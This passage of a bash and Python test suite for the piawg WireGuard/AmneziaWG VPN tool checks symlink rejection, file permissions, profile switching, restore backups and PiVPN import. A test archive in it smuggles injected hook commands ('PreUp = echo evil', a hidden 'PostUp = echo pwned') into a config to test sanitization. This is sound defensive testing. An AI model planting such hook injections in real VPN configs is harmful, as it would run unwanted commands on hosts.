    attrs = termios.tcgetattr(s_fd)
    attrs[3] |= termios.ECHOCTL
    termios.tcsetattr(s_fd, termios.TCSANOW, attrs)

pty_env = os.environ.copy()
pty_env.pop("NO_COLOR", None)
proc = subprocess.Popen(
    [stat_bin, "--dir", stat_dir, "--iface", "awg0", "--awg", stat_awg, "-live"],
    stdin=s_fd, stdout=s_fd, stderr=s_fd, env=pty_env, close_fds=True,
)
buf = b""
deadline = time.monotonic() + 8.0
sent_hup = False
while time.monotonic() < deadline:
    r, _, _ = select.select([m_fd], [], [], 0.1)
    if r:
        try:
            chunk = os.read(m_fd, 4096)
        except OSError:
            break
        if not chunk:
            break
        buf += chunk
        if not sent_hup and b"\033[?25l" in buf and b"Live Bandwidth Monitor" in buf:
            proc.send_signal(signal.SIGHUP)
            sent_hup = True
    if sent_hup and proc.poll() is not None:
        # Drain remaining output
        while True:
            r2, _, _ = select.select([m_fd], [], [], 0.05)
            if not r2:
                break
            try:
                c2 = os.read(m_fd, 4096)
                if not c2:
                    break
                buf += c2
            except OSError:
                break
        break

proc.wait(timeout=5)
assert sent_hup, "Never observed initial -live frame before timeout"
assert b"\033[?25h" in buf, f"SIGHUP did not restore cursor visibility (\\033[?25h): {buf!r}"
if hasattr(termios, "ECHOCTL"):
    post_attrs = termios.tcgetattr(s_fd)
    assert (post_attrs[3] & termios.ECHOCTL) != 0, "SIGHUP left ECHOCTL disabled on TTY"
os.close(s_fd)
os.close(m_fd)
PY

# 33e. M6: Private 0600 live_state file, symlink rejection on live_state & RELOAD_LOCK, and non-/tmp default RELOAD_LOCK
python3 -B - "$ROOT_DIR/bin/piawg-stat" "$B2_M3_DIR/traffic.db" << 'PY' || fail "M6: live_state permissions or symlink rejection failed"
import importlib.machinery, importlib.util, os, stat, sys

stat_path, db_path = sys.argv[1:3]
loader = importlib.machinery.SourceFileLoader("piawg_stat_m6", stat_path)
spec = importlib.util.spec_from_loader(loader.name, loader)
mod = importlib.util.module_from_spec(spec)
loader.exec_module(mod)

mod.write_live_state(db_path, 1234567890, {"pad1": {"cur_down_bps": 100.0}})
lsp = mod.live_state_path(db_path)
expected_dirs = ("/run", os.path.dirname(os.path.abspath(db_path)))
assert os.path.dirname(lsp) in expected_dirs and os.path.dirname(lsp) != "/tmp", f"live_state_path unexpectedly used world-writable /tmp: {lsp}"
mode = stat.S_IMODE(os.lstat(lsp).st_mode)
assert mode == 0o600, f"Expected 0600 on live_state file {lsp}, got {oct(mode)}"
assert mod.read_live_state(db_path)["ts"] == 1234567890

# Replace live_state file with symlink -> read_live_state must refuse to follow it
os.unlink(lsp)
target_json = db_path + ".fake.json"
with open(target_json, "w") as f:
    f.write('{"ts": 9999999999, "clients": {}}')
os.symlink(target_json, lsp)
assert mod.read_live_state(db_path) is None, "read_live_state followed a symlink!"
os.unlink(lsp)
os.unlink(target_json)
PY

! grep -q 'RELOAD_LOCK=.*"/tmp/piawg.reloading"' "$PIAWG_BIN" "$ENTRYPOINT_BIN" || fail "M6: hardcoded /tmp/piawg.reloading still present"
SYM_RL_TARGET="$TMP_ROOT/reload_symlink_victim"
echo "ORIGINAL" > "$SYM_RL_TARGET"
SYM_RL_LOCK="$TMP_ROOT/sym.reloading"
ln -s "$SYM_RL_TARGET" "$SYM_RL_LOCK"
if PIAWG_RELOAD_LOCK="$SYM_RL_LOCK" PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_SKIP_SYNC=1 PIAWG_DIR="$B2_M3_DIR" REAL_AWG="$B2_M3_AWG" "$PIAWG_BIN" -rs 1 -y &>/dev/null; then
  fail "M6: piawg -rs succeeded despite symlinked PIAWG_RELOAD_LOCK"
fi
[[ "$(cat "$SYM_RL_TARGET")" == "ORIGINAL" ]] || fail "M6: symlinked PIAWG_RELOAD_LOCK overwrote victim file"
rm -f "$SYM_RL_LOCK" "$SYM_RL_TARGET"

[[ ! -d "$ROOT_DIR/bin/__pycache__" ]] || fail "L4/Batch2: bin/__pycache__ was created during test suite execution"
pass "[Stats/Audit] Verify Batch 2 regressions (bucket flushes, counter resets, SIGPIPE/SIGHUP, and termios restore)"

# ------------------------------------------------------------------------------
# 34. v1.8.0: Native WireGuard (wg) profile, transitions, verify_awg_reload & PTY menu
# ------------------------------------------------------------------------------
WG_DIR="$TMP_ROOT/wg_profile_test"
WG_BIN="$TMP_ROOT/wg_mock_bin"
mkdir -p "$WG_DIR/keys" "$WG_DIR/configs" "$WG_DIR/backups" "$WG_BIN"

cat << 'EOF' > "$WG_BIN/awg"
#!/bin/bash
case "$1" in
  genkey) echo "cPRIVATEKEYWG000000000000000000000000000000=" ;;
  pubkey) echo "cPUBLICKEYWG0000000000000000000000000000000=" ;;
  genpsk) echo "cPSKKEYWG0000000000000000000000000000000000=" ;;
  show)
    if [[ -n "${MOCK_AWG_SHOW_FILE:-}" && -f "$MOCK_AWG_SHOW_FILE" ]]; then
      cat "$MOCK_AWG_SHOW_FILE"
    else
      printf 'interface: awg0\n  listening port: 51820\n  header protection key: (none)\n  random trailers: off\n  disable cookies: off\n  content padding addition: 0\n'
    fi
    ;;
  syncconf|strip) exit 0 ;;
esac
EOF
cat << 'EOF' > "$WG_BIN/awg-quick"
#!/bin/bash
exit 0
EOF
cat << 'EOF' > "$WG_BIN/ip"
#!/bin/bash
if [[ "$1" == "link" && "$2" == "show" ]]; then
  echo "9: awg0: <POINTOPOINT,NOARP,UP,LOWER_UP> mtu 1280"
  exit 0
fi
if [[ "$1" == "route" && "$2" == "show" ]]; then
  echo "default via 172.17.0.1 dev eth0"
  exit 0
fi
exit 0
EOF
cat << 'EOF' > "$WG_BIN/iptables"
#!/bin/bash
if [[ "$1" == "-w" ]]; then
  shift
  [[ "$1" =~ ^[0-9]+$ ]] && shift
fi
if [[ "$1" == "-t" && "$2" == "nat" && "$3" == "-S" ]]; then
  echo "-A POSTROUTING -s 10.8.1.0/24 -o eth0 -j MASQUERADE"
  exit 0
fi
if [[ "$1" == "-t" && "$2" == "filter" && "$3" == "-S" ]]; then
  echo "-A FORWARD -i awg0 -p tcp -m tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu"
  echo "-A FORWARD -o awg0 -p tcp -m tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu"
  echo "-A FORWARD -i awg0 -j ACCEPT"
  echo "-A FORWARD -o awg0 -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT"
  exit 0
fi
exit 0
EOF
cat << 'EOF' > "$WG_BIN/ss"
#!/bin/bash
echo "UNCONN 0 0 0.0.0.0:51820 0.0.0.0:*"
EOF
cat << 'EOF' > "$WG_BIN/qrencode"
#!/bin/bash
cat >/dev/null
echo "[MOCK-QR]"
EOF
chmod +x "$WG_BIN"/*

cat << EOF > "$WG_DIR/setupVars.conf"
PIAWG_IFACE="awg0"
PIAWG_DIR="$WG_DIR"
PIAWG_HOST="wg.example.com"
PIAWG_PORT="51820"
PIAWG_DNS1="1.1.1.1"
PIAWG_SUBNET="10.8.1"
PIAWG_MTU="1280"
PIAWG_ALLOWED_IPS="0.0.0.0/0"
PIAWG_KEEPALIVE="25"
PIAWG_USE_PSK="1"
PIAWG_IPV6_BLOCK="0"
PIAWG_LAN_BYPASS=""
PIAWG_BACKUP_DIR="$WG_DIR/backups"
PIAWG_NET_MODE="host"
EOF
echo "sPRIVATEKEY0000000000000000000000000000000=" > "$WG_DIR/keys/server_priv"
echo "sPUBLICKEY00000000000000000000000000000000=" > "$WG_DIR/keys/server_pub"
cat << 'EOF' > "$WG_DIR/awg0.conf"
[Interface]
Address = 10.8.1.1/24
ListenPort = 51820
MTU = 1280
PrivateKey = sPRIVATEKEY0000000000000000000000000000000=
Jc = 4
Jmin = 20
Jmax = 60
S1 = 16
S2 = 16
S3 = 16
S4 = 16
H1 = 1
H2 = 2
H3 = 3
H4 = 4
I1 = <b 0x0001000c2112a442><r 12><b 0x00260008><r 8>
HeaderProtectionKey = hpkKEY0000000000000000000000000000000000000=
RandomTrailers = on
ContentPaddingAddition = 10-100
DisableCookies = on

PostUp = iptables -C FORWARD -o %i -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT 2>/dev/null || iptables -I FORWARD -o %i -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT; iptables -C FORWARD -i %i -j ACCEPT 2>/dev/null || iptables -I FORWARD -i %i -j ACCEPT; iptables -t nat -C POSTROUTING -s 10.8.1.0/24 -o eth0 -j MASQUERADE 2>/dev/null || iptables -t nat -A POSTROUTING -s 10.8.1.0/24 -o eth0 -j MASQUERADE
PostDown = while iptables -D FORWARD -o %i -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT 2>/dev/null; do :; done; while iptables -D FORWARD -i %i -j ACCEPT 2>/dev/null; do :; done; while iptables -t nat -D POSTROUTING -s 10.8.1.0/24 -o eth0 -j MASQUERADE 2>/dev/null; do :; done
PostUp = iptables -C FORWARD -o %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu 2>/dev/null || iptables -I FORWARD 1 -o %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu; iptables -C FORWARD -i %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu 2>/dev/null || iptables -I FORWARD 1 -i %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu
PostDown = while iptables -D FORWARD -i %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu 2>/dev/null; do :; done; while iptables -D FORWARD -o %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu 2>/dev/null; do :; done
EOF
chmod 600 "$WG_DIR/awg0.conf" "$WG_DIR/setupVars.conf" "$WG_DIR/keys/"*
touch "$WG_DIR/.obfs_initialized"

run_wg_piawg() {
  PATH="$WG_BIN:$PATH" PIAWG_DIR="$WG_DIR" REAL_AWG="$WG_BIN/awg" AWG_QUICK="$WG_BIN/awg-quick" \
    PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC="${WG_SKIP_SYNC:-0}" PIAWG_TEST_NET_MODE="host" "$PIAWG_BIN" "$@"
}

# Add a client in 3.1 mode, then switch 3.1 -> wg
WG_SKIP_SYNC=1 run_wg_piawg -a wgclient -y >/dev/null
grep -q '^HeaderProtectionKey =' "$WG_DIR/configs/wgclient.conf" || fail "wg test: expected 3.1 params before switch"

wg_sw_out=$(run_wg_piawg -obfs wg -y 2>&1) || fail "wg test: 3.1 -> wg switch failed: $wg_sw_out"
echo "$wg_sw_out" | grep -q "Native WireGuard (No Obfuscation)" || fail "wg test: missing Native WireGuard label"
! grep -qE '^(Jc|Jmin|Jmax|S[1-4]|H[1-4]|I[1-5]|HeaderProtectionKey|RandomTrailers|ContentPaddingAddition|DisableCookies|RekeyAfterTime|KeepaliveTimeout)[[:space:]]*=' "$WG_DIR/awg0.conf" || fail "wg test: awg0.conf still has AWG keys after switching to wg"
! grep -qE '^(Jc|Jmin|Jmax|S[1-4]|H[1-4]|I[1-5]|HeaderProtectionKey|RandomTrailers|ContentPaddingAddition|DisableCookies|RekeyAfterTime|KeepaliveTimeout)[[:space:]]*=' "$WG_DIR/configs/wgclient.conf" || fail "wg test: client conf still has AWG keys after switching to wg"

# New client added in wg mode, -l, -qr, and -d all emit zero AWG keys and show wg profile
WG_SKIP_SYNC=1 run_wg_piawg -a wgclient2 -y >/dev/null
! grep -qE '^(Jc|Jmin|Jmax|S[1-4]|H[1-4]|I[1-5]|HeaderProtectionKey)[[:space:]]*=' "$WG_DIR/configs/wgclient2.conf" || fail "wg test: newly added client in wg mode has AWG keys"
wg_list_out=$(run_wg_piawg -l)
echo "$wg_list_out" | grep -q "wgclient2" || fail "wg test: -l missing wgclient2"
wg_qr_out=$(run_wg_piawg -qr wgclient2)
echo "$wg_qr_out" | grep -q "MOCK-QR" || fail "wg test: -qr failed in wg mode"
wg_dbg_out=$(run_wg_piawg -d 2>&1 || true)
echo "$wg_dbg_out" | grep -q "Active Profile: Native WireGuard (No Obfuscation)" || fail "wg test: -d missing Native WireGuard profile label"
echo "$wg_dbg_out" | grep -q "Native WireGuard mode active" || fail "wg test: -d missing wg [INFO] branch"
echo "$wg_dbg_out" | grep -q "piawg -obfs 2.0" || fail "wg test: -d missing switch hint"

# CLI rotate in wg mode must fail
if wg_rot_err=$(run_wg_piawg -obfs rotate -y 2>&1); then
  fail "wg test: CLI 'piawg -obfs rotate' unexpectedly succeeded in wg mode"
fi
echo "$wg_rot_err" | grep -qi "Cannot rotate.*wg" || fail "wg test: unexpected error for rotate in wg mode: $wg_rot_err"

# Interactive PTY menu in wg mode: hides 3) rotate, rejects '3' & 'rotate' with error + re-prompt (1-2, Enter to cancel), then cancels cleanly on empty Enter
python3 - "$PIAWG_BIN" "$WG_DIR" "$WG_BIN" << 'PY' || fail "wg test: interactive PTY menu checks failed"
import os, pty, select, subprocess, sys, time

piawg, wg_dir, wg_bin = sys.argv[1:4]
env = os.environ.copy()
env["PATH"] = f"{wg_bin}:{env.get('PATH', '')}"
env["PIAWG_DIR"] = wg_dir
env["REAL_AWG"] = f"{wg_bin}/awg"
env["AWG_QUICK"] = f"{wg_bin}/awg-quick"
env["PIAWG_NO_SUDO"] = "1"
env["PIAWG_SKIP_SYNC"] = "1"

def run_pty(send_text):
    m_fd, s_fd = pty.openpty()
    proc = subprocess.Popen(
        [piawg, "-obfs"],
        stdin=s_fd, stdout=s_fd, stderr=s_fd,
        env=env, close_fds=True, start_new_session=True,
    )
    os.close(s_fd)
    buf = b""
    stage = 0
    deadline = time.monotonic() + 8.0
    try:
        while time.monotonic() < deadline:
            r, _, _ = select.select([m_fd], [], [], 0.1)
            if r:
                try:
                    chunk = os.read(m_fd, 4096)
                except OSError:
                    break
                if not chunk:
                    break
                buf += chunk
                if stage == 0 and b"Select option (1-2, Enter to cancel): " in buf:
                    os.write(m_fd, (send_text + "\n").encode())
                    stage = 1
                elif stage == 1 and buf.count(b"Select option (1-2, Enter to cancel): ") >= 2:
                    os.write(m_fd, b"\n")
                    stage = 2
            if proc.poll() is not None:
                while True:
                    r2, _, _ = select.select([m_fd], [], [], 0.05)
                    if not r2:
                        break
                    try:
                        c2 = os.read(m_fd, 4096)
                        if not c2:
                            break
                        buf += c2
                    except OSError:
                        break
                break
        try:
            rc = proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.terminate()
            try:
                proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                proc.kill()
                proc.wait(timeout=2)
            raise AssertionError(f"PTY menu timed out waiting for exit (stage={stage}): {buf.decode('utf-8', errors='replace')}")
        return rc, buf.decode("utf-8", errors="replace"), stage
    finally:
        if proc.poll() is None:
            proc.kill()
            proc.wait(timeout=2)
        os.close(m_fd)

rc3, out3, st3 = run_pty("3")
assert rc3 == 0 and st3 == 2, f"Expected retry + clean cancel for '3' in wg menu, got rc={rc3}, stage={st3}\n{out3}"
assert "3) rotate" not in out3, f"wg menu should hide '3) rotate': {out3}"
assert "(1-2, Enter to cancel): " in out3, f"wg menu should prompt (1-2, Enter to cancel): {out3}"
assert "Choose 1-2" in out3, f"Typing '3' in wg menu should report invalid 1-2 choice: {out3}"
assert "Operation cancelled" in out3, f"Empty Enter after '3' did not cancel cleanly: {out3}"

rc_rot, out_rot, st_rot = run_pty("rotate")
assert rc_rot == 0 and st_rot == 2, f"Expected retry + clean cancel for 'rotate' in wg menu, got rc={rc_rot}, stage={st_rot}\n{out_rot}"
assert "Cannot rotate" in out_rot and "wg" in out_rot, f"Typing 'rotate' in wg menu should print wg-mode error: {out_rot}"
assert "Operation cancelled" in out_rot, f"Empty Enter after 'rotate' did not cancel cleanly: {out_rot}"
PY

# verify_awg_reload rejects stale jc / rekey after time in wg mode
STALE_SHOW="$TMP_ROOT/wg_stale_show.txt"
printf 'interface: awg0\n  listening port: 51820\n  jc: 4\n' > "$STALE_SHOW"
stale_out=""
if stale_out=$(MOCK_AWG_SHOW_FILE="$STALE_SHOW" run_wg_piawg -obfs wg -y 2>&1); then
  fail "wg test: verify_awg_reload did not reject stale jc in wg mode"
fi
echo "$stale_out" | grep -q "stale AmneziaWG obfuscation parameter" || fail "wg test: missing expected stale AmneziaWG error for jc: $stale_out"
printf 'interface: awg0\n  listening port: 51820\n  rekey after time: 100-120\n' > "$STALE_SHOW"
stale_out=""
if stale_out=$(MOCK_AWG_SHOW_FILE="$STALE_SHOW" run_wg_piawg -obfs wg -y 2>&1); then
  fail "wg test: verify_awg_reload did not reject stale rekey after time in wg mode"
fi
echo "$stale_out" | grep -q "stale AmneziaWG obfuscation parameter" || fail "wg test: missing expected stale AmneziaWG error for rekey after time: $stale_out"
rm -f "$STALE_SHOW"

# Transition wg -> 2.0 -> wg cleanly
run_wg_piawg -obfs 2.0 -y >/dev/null || fail "wg test: wg -> 2.0 transition failed"
grep -q '^S4 =' "$WG_DIR/awg0.conf" || fail "wg test: awg0.conf missing S4 after wg -> 2.0"
run_wg_piawg -obfs wg -y >/dev/null || fail "wg test: 2.0 -> wg transition failed"
! grep -q '^S4 =' "$WG_DIR/awg0.conf" || fail "wg test: awg0.conf still has S4 after 2.0 -> wg"

# Completions include wg
grep -q '2.0 3.1 utr 1.5 wg rotate' "$ROOT_DIR/completions/piawg" || fail "wg test: completions/piawg missing wg"
pass "[Obfuscation/WG] Support native WireGuard (wg) profile, transitions, reload verify, PTY menu, and completions"

# ------------------------------------------------------------------------------
# 35. v1.8.0: Pre-restore _run_backup & failure propagation (non-blocking)
# ------------------------------------------------------------------------------
PRB_DIR="$TMP_ROOT/pre_restore_bk_test"
mkdir -p "$PRB_DIR/keys" "$PRB_DIR/configs" "$PRB_DIR/backups"
cp "$WG_DIR/setupVars.conf" "$PRB_DIR/setupVars.conf"
sed -i "s|$WG_DIR|$PRB_DIR|g" "$PRB_DIR/setupVars.conf"
cp "$WG_DIR/awg0.conf" "$PRB_DIR/awg0.conf"
cp "$WG_DIR/keys/server_priv" "$PRB_DIR/keys/server_priv"
cp "$WG_DIR/keys/server_pub" "$PRB_DIR/keys/server_pub"
chmod 600 "$PRB_DIR/awg0.conf" "$PRB_DIR/setupVars.conf" "$PRB_DIR/keys/"*

# Create initial backup
PATH="$WG_BIN:$PATH" PIAWG_DIR="$PRB_DIR" REAL_AWG="$WG_BIN/awg" PIAWG_NO_SUDO=1 PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_SKIP_SYNC=1 \
  "$PIAWG_BIN" -bk >/dev/null
prb_init_bk=$(ls -1 "$PRB_DIR/backups"/*.tgz | head -n 1)
prb_count_before=$(ls -1 "$PRB_DIR/backups"/*.tgz | wc -l)

# Native restore should create a pre-restore backup (count increases by 1)
sleep 1
prb_out=$(PATH="$WG_BIN:$PATH" PIAWG_DIR="$PRB_DIR" REAL_AWG="$WG_BIN/awg" PIAWG_NO_SUDO=1 PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_SKIP_SYNC=1 \
  "$PIAWG_BIN" -rs "$(basename "$prb_init_bk")" -y 2>&1)
echo "$prb_out" | grep -q "Creating pre-restore backup" || fail "pre-restore backup message missing"
prb_count_after=$(ls -1 "$PRB_DIR/backups"/*.tgz | wc -l)
(( prb_count_after == prb_count_before + 1 )) || fail "pre-restore backup was not created (before=$prb_count_before, after=$prb_count_after)"

# Failure policy: mock gzip to exit 1 so _run_backup fails under `if ! _run_backup`.
# Default must abort without modifying live configs or leaving truncated .tgz files;
# -force must override with a warning and complete restore.
PRB_FAIL_BIN="$TMP_ROOT/prb_fail_bin"
PRB_TMPDIR="$TMP_ROOT/prb_tmpdir"
mkdir -p "$PRB_FAIL_BIN" "$PRB_TMPDIR"
printf '#!/bin/bash\nexit 1\n' > "$PRB_FAIL_BIN/gzip"
chmod +x "$PRB_FAIL_BIN/gzip"
echo "# LIVE_SENTINEL_MARKER" >> "$PRB_DIR/awg0.conf"
echo "dummy-db-for-tmp-cleanup" > "$PRB_DIR/traffic.db"
chmod 600 "$PRB_DIR/traffic.db"
prb_count_pre_fail=$(ls -1 "$PRB_DIR/backups"/*.tgz | wc -l)
sleep 1
if prb_abort_out=$(TMPDIR="$PRB_TMPDIR" PATH="$PRB_FAIL_BIN:$WG_BIN:$PATH" PIAWG_DIR="$PRB_DIR" REAL_AWG="$WG_BIN/awg" PIAWG_NO_SUDO=1 PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_SKIP_SYNC=1 \
  "$PIAWG_BIN" -rs "$(basename "$prb_init_bk")" -y 2>&1); then
  fail "cmd_restore did not abort by default when pre-restore backup failed: $prb_abort_out"
fi
echo "$prb_abort_out" | grep -q "Pre-restore backup failed; aborting restore" || fail "cmd_restore abort message missing: $prb_abort_out"
echo "$prb_abort_out" | grep -q -- "-force" || fail "cmd_restore abort message should mention -force: $prb_abort_out"
grep -q "# LIVE_SENTINEL_MARKER" "$PRB_DIR/awg0.conf" || fail "cmd_restore modified live config despite pre-restore backup abort"
prb_count_post_abort=$(ls -1 "$PRB_DIR/backups"/*.tgz | wc -l)
(( prb_count_post_abort == prb_count_pre_fail )) || fail "failed _run_backup left behind a truncated archive (before=$prb_count_pre_fail, after=$prb_count_post_abort)"
[[ -z "$(find "$PRB_DIR/backups" -maxdepth 1 -name '*.tgz' -size 0)" ]] || fail "failed _run_backup left a 0-byte .tgz file"
[[ -z "$(ls -A "$PRB_TMPDIR")" ]] || fail "failed _run_backup (abort) left temp files in TMPDIR: $(ls -la "$PRB_TMPDIR")"
[[ -z "$(find "$PRB_DIR/backups" -maxdepth 1 -name '.piawg-bk.*')" ]] || fail "failed _run_backup (abort) left hidden .piawg-bk.* temp files"

# -force overrides failed pre-restore backup with warning and completes restore
prb_force_out=$(TMPDIR="$PRB_TMPDIR" PATH="$PRB_FAIL_BIN:$WG_BIN:$PATH" PIAWG_DIR="$PRB_DIR" REAL_AWG="$WG_BIN/awg" PIAWG_NO_SUDO=1 PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_SKIP_SYNC=1 \
  "$PIAWG_BIN" -rs "$(basename "$prb_init_bk")" -y -force 2>&1) || fail "cmd_restore -force failed when pre-restore backup failed: $prb_force_out"
echo "$prb_force_out" | grep -q "WARNING: Pre-restore backup failed; continuing with restore due to -force" || fail "cmd_restore -force did not warn: $prb_force_out"
echo "$prb_force_out" | grep -q "Restored backup:" || fail "cmd_restore -force did not complete restore: $prb_force_out"
! grep -q "# LIVE_SENTINEL_MARKER" "$PRB_DIR/awg0.conf" || fail "cmd_restore -force did not overwrite live config"
prb_count_post_force=$(ls -1 "$PRB_DIR/backups"/*.tgz | wc -l)
(( prb_count_post_force == prb_count_pre_fail )) || fail "failed _run_backup under -force left behind a truncated archive"
[[ -z "$(ls -A "$PRB_TMPDIR")" ]] || fail "failed _run_backup (-force) left temp files in TMPDIR: $(ls -la "$PRB_TMPDIR")"
[[ -z "$(find "$PRB_DIR/backups" -maxdepth 1 -name '.piawg-bk.*')" ]] || fail "failed _run_backup (-force) left hidden .piawg-bk.* temp files"
pass "[Restore] Run pre-restore safety backup with atomic cleanup, default abort, and -force override"

# ------------------------------------------------------------------------------
# 36. v1.8.0: PiVPN WireGuard import, 2-pass sanitization, hooks, epochs & security
# ------------------------------------------------------------------------------
PIVPN_DIR="$TMP_ROOT/pivpn_import_test"
mkdir -p "$PIVPN_DIR/keys" "$PIVPN_DIR/configs" "$PIVPN_DIR/backups"
cat << EOF > "$PIVPN_DIR/setupVars.conf"
PIAWG_IFACE="awg0"
PIAWG_DIR="$PIVPN_DIR"
PIAWG_HOST="old.example.com"
PIAWG_PORT="443"
PIAWG_DNS1="9.9.9.9"
PIAWG_DNS2=""
PIAWG_SUBNET="10.8.1"
PIAWG_MTU="1280"
PIAWG_ALLOWED_IPS="0.0.0.0/0"
PIAWG_KEEPALIVE="25"
PIAWG_USE_PSK="1"
PIAWG_IPV6_BLOCK="0"
PIAWG_LAN_BYPASS="192.168.1.0/24"
PIAWG_BACKUP_DIR="$PIVPN_DIR/backups"
PIAWG_NET_MODE="bridge"
EOF
cp "$WG_DIR/awg0.conf" "$PIVPN_DIR/awg0.conf"
cp "$WG_DIR/keys/server_priv" "$PIVPN_DIR/keys/server_priv"
cp "$WG_DIR/keys/server_pub" "$PIVPN_DIR/keys/server_pub"
echo "dummy-old-db" > "$PIVPN_DIR/traffic.db"
chmod 600 "$PIVPN_DIR/awg0.conf" "$PIVPN_DIR/setupVars.conf" "$PIVPN_DIR/traffic.db" "$PIVPN_DIR/keys/"*

# Build rich PiVPN test archives (etc/-only, full with home/+root/, OpenVPN, empty stems, malicious)
python3 - "$PIVPN_DIR/backups" << 'PY'
import io, os, sys, tarfile

bdir = sys.argv[1]

def make_tgz(name, entries):
    path = os.path.join(bdir, name)
    with tarfile.open(path, "w:gz") as tf:
        for item in entries:
            arcname, content = item[0], item[1]
            mtype = item[2] if len(item) > 2 else "file"
            ti = tarfile.TarInfo(arcname)
            if mtype == "dir":
                ti.type = tarfile.DIRTYPE
                ti.mode = 0o700
                tf.addfile(ti)
            elif mtype == "symlink":
                ti.type = tarfile.SYMTYPE
                ti.linkname = content
                tf.addfile(ti)
            else:
                data = content.encode("utf-8") if isinstance(content, str) else content
                ti.size = len(data)
                ti.mode = 0o600
                tf.addfile(ti, io.BytesIO(data))

long_name_1 = "a" * 123
long_name_2 = "a" * 122 + "b"
long_name_125 = "b" * 125

wg0_crlf = (
    "[Interface]\r\n"
    "PrivateKey = pivpnSRVPRIV0000000000000000000000000000000=\r\n"
    "Address = 10.6.0.1/24\r\n"
    "ListenPort = 51820\r\n"
    "SaveConfig = true\r\n"
    "PreUp = echo evil\r\n"
    "PostUp = iptables -A FORWARD -i wg0 -j ACCEPT; echo custom\r\n"
    "PostDown = iptables -D FORWARD -i wg0 -j ACCEPT\r\n"
    "\r\n"
    "### begin alice ###\r\n"
    "  PostUp = echo pwned\r\n"
    "[Peer]\r\n"
    "PublicKey = pubAlice00000000000000000000000000000000000=\r\n"
    "AllowedIPs = 10.6.0.2/32\r\n"
    "### end alice ###\r\n"
    "\r\n"
    "### begin Alice ###\r\n"
    "[Peer]\r\n"
    "PublicKey = pubAliceCap00000000000000000000000000000000=\r\n"
    "AllowedIPs = 10.6.0.3/32\r\n"
    "### end Alice ###\r\n"
    "\r\n"
    "#[disabled] ### begin user@host.com ###\r\n"
    "#[disabled] [Peer]\r\n"
    "#[disabled] PublicKey = pubUser000000000000000000000000000000000000=\r\n"
    "#[disabled] AllowedIPs = 10.6.0.4/32\r\n"
    "#[disabled] ### end user@host.com ###\r\n"
    "\r\n"
    "### begin .dotclient ###\r\n"
    "[Peer]\r\n"
    "PublicKey = pubDot0000000000000000000000000000000000000=\r\n"
    "AllowedIPs = 10.6.0.5/32\r\n"
    "### end .dotclient ###\r\n"
    "\r\n"
    "### begin 123 ###\r\n"
    "[Peer]\r\n"
    "PublicKey = pubNum0000000000000000000000000000000000000=\r\n"
    "AllowedIPs = 10.6.0.6/32\r\n"
    "### end 123 ###\r\n"
    "\r\n"
    "### begin Server ###\r\n"
    "[Peer]\r\n"
    "PublicKey = pubSrvC000000000000000000000000000000000000=\r\n"
    "AllowedIPs = 10.6.0.7/32\r\n"
    "### end Server ###\r\n"
    "\r\n"
    f"### begin {long_name_1} ###\r\n"
    "[Peer]\r\n"
    "PublicKey = pubLong100000000000000000000000000000000000=\r\n"
    "AllowedIPs = 10.6.0.8/32\r\n"
    f"### end {long_name_1} ###\r\n"
    "\r\n"
    f"### begin {long_name_2} ###\r\n"
    "[Peer]\r\n"
    "PublicKey = pubLong200000000000000000000000000000000000=\r\n"
    "AllowedIPs = 10.6.0.9/32\r\n"
    f"### end {long_name_2} ###\r\n"
    "\r\n"
    f"### begin {long_name_125} ###\r\n"
    "[Peer]\r\n"
    "PublicKey = pubLong125000000000000000000000000000000000=\r\n"
    "AllowedIPs = 10.6.0.10/32\r\n"
    f"### end {long_name_125} ###\r\n"
)

alice_conf_crlf = (
    "[Interface]\r\n"
    "PrivateKey = privAlice0000000000000000000000000000000000=\r\n"
    "Address = 10.6.0.2/24\r\n"
    "DNS = 1.1.1.1, 8.8.8.8\r\n"
    "\r\n"
    "[Peer]\r\n"
    "PublicKey = srvPub0000000000000000000000000000000000000=\r\n"
    "Endpoint = [2001:db8::42]:51820\r\n"
    "AllowedIPs = 0.0.0.0/0\r\n"
)

dot_conf_with_mtu = (
    "[Interface]\r\n"
    "PrivateKey = privDot000000000000000000000000000000000000=\r\n"
    "Address = 10.6.0.5/32\r\n"
    "MTU = 1420\r\n"
    "DNS = 1.1.1.1\r\n"
    "\r\n"
    "[Peer]\r\n"
    "PublicKey = srvPub0000000000000000000000000000000000000=\r\n"
    "Endpoint = [2001:db8::42]:51820\r\n"
    "AllowedIPs = 0.0.0.0/0\r\n"
)

clients_txt_crlf = (
    "alice pubAlice00000000000000000000000000000000000= 1700000000\r\n"
    ".dotclient pubDot0000000000000000000000000000000000000= 1700000100\r\n"
    "user@host.com pubUser000000000000000000000000000000000000= notanepoch\r\n"
    "missingclient pubMiss000000000000000000000000000000000000= 1700000200\r\n"
)

# 1. Full PiVPN archive (including home/pi/configs + root/configs duplicates)
make_tgz("pivpn-full.tgz", [
    ("etc/wireguard/wg0.conf", wg0_crlf),
    ("etc/wireguard/keys/alice_priv", "privAlice\r\n"),
    ("etc/wireguard/keys/alice_pub", "pubAlice\r\n"),
    ("etc/wireguard/keys/user@host.com_priv", "privUser\r\n"),
    ("etc/wireguard/keys/.dotclient_priv", "privDot\r\n"),
